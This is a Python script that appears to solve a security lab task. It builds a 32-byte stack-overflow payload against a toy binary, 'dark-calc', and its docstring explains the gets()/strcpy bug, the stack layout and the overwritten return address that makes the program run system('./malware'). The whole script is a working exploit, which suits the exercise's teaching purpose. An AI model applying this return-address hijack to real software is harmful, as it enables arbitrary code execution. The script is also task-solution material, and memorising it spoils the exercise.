#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc (return into eval's system()).

The bug
-------
`input()` reads into `char expression[16]` with the unsafe `gets()` and, before
returning, does `strcpy(command_buf, expression)`.  Anything longer than 16
bytes therefore spills over the saved %rbp and the return address of `input()`:

    rbp-0x10 : expression[16]     <- gets() buffer
    rbp+0x00 : saved %rbp
    rbp+0x08 : return address      <- hijacked here

The exploit
-----------
`eval()` already contains exactly the code we want to run:

    0x401a6b <eval+0x94>:  mov    edi,0x6030d0   ; rdi = command_buf
    0x401a70:              call   0x4017e0 <system@plt>

So we put the shell command "./malware" into `command_buf` (the overlong
input is copied there by `strcpy`) and overwrite `input()`'s return address
with 0x401a6b.  When `input()` returns, dark-calc itself executes
`system("./malware")`.

`#` is a shell comment: the binary bytes that follow the command (padding and
the high bytes of the return address) are ignored by the shell, so the
effective command is just `./malware`.

Payload layout (32 bytes):

    0x00..0x0a  "./malware;#"     command copied into command_buf
    0x0b..0x0f  "AAAAA"           rest of expression[16]
    0x10..0x17  "BBBBBBBB"        saved %rbp (value irrelevant, we crash later)
    0x18..0x1f  0x401a6b          overwritten return address
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

CMD = b"./malware;#"          # shell command + comment
RET = 0x401A6B                # eval+0x94: mov edi,command_buf ; call system@plt

payload = CMD                 #  0..10  copied into command_buf
payload += b"A" * 5           # 11..15  rest of expression[16]
payload += b"B" * 8           # 16..23  saved %rbp
payload += p64(RET)           # 24..31  overwritten return address

sys.stdout.buffer.write(payload)
